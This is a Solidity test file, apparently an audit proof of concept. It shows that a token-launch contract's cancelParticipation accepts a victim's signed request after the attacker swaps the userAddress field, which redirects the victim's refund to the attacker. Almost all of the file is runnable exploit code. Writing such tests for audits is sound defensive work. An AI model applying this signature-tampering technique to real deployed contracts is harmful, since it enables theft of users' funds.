// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L10_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _victimParticipates();

        CancelParticipationRequest memory req = _victimCancelRequest();
        bytes memory victimSig = _signRequest(abi.encode(req));

        // Untrusted relayer swaps the recipient/userAddress to itself.
        req.userAddress = attacker;

        vm.prank(attacker);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.cancelParticipation.selector, req, victimSig)
        );
        assertTrue(ok, "attack did not succeed");
    }

    function _victimParticipates() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _victimCancelRequest() private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
